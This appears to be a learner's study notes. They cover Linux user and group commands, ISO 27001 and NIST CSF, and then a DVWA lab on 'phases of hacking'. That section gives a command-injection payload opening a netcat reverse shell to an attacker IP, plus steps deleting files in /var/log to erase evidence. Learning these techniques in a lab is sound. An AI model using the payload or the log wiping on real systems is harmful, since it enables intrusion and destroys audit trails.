ls -la *used to check the file information.
to create new users.
==>sudo adduser [newusername]
*this command is used to create a new user in linux.
==>sudo usermod -aG sudo [newusername]
*this command is used to get permission for the new user.
==>su -[newusername]
*it is used to switch the user from one to another user.
==> id [newusername] 
*it used for checking the uid, gid.
==>sudo deluser [newusername]
*it is used to remove the user from the linux,
==>cat /etc/passwd
*it is used to checking is there any existing users.
 to create groups for the users.
==> sudo groupadd [newgroupname]
*to creat a new group.
==>cat /etc/group
*it is used for to check the existing groups available.
==>sudo usermod -aG [newgroupname] [username]
*in this command the user will add into the groups.
==>groups [username]
*to check the user added to group or not.
==>sudo chown :[groupnmae] [filename]
*this is for to change the group name of the file.

ISO standards [international organization for standardization]
 in this learnt about the iso standards. where it's used  & importance is CIA process it is used in global companies.
ISO 27001 key concepts, NIST cybersecurity framework (CSF), NIST CSF core function, NIST CSF benefits, linux chown command, chowmn advanced usage.


phases of hacking:
gaining access: it means gathering the information from victim ipadd in the vulnerable site.
Maintaining: it the process to connect the attacker to victim vulnerable site by using the command and the attacker can access through the it's os terminal. 
step 1: copy the victim ip add and open through the browser and open the DVWA in that select the command execute 
step 2: enter the command [attackerip && nc attackerip portnumber -e/bin/bash]
step 3:before to start step 2 enter this command in the attacker terminal [nc -lvnp]*nc-netcat, l-listen, v-vost, n-net, p-port.
step 4: run the command after started it will connect to the attacker. now the attacker can hack the victim detailes.
this is called maintaining access. it is a longterm process untill exit it will processing in the background.
  
clearing track: this phase indicates the clear all the evidence after the hack by clearing everything log details.
 by using command [cd /var/log]
step 1: cd /var/log
*change the directory to var/log
step 2: ls
step 3: cat log file name
step 4: rm -rf log file name.

these are the topics have learned today and by practicing with example.

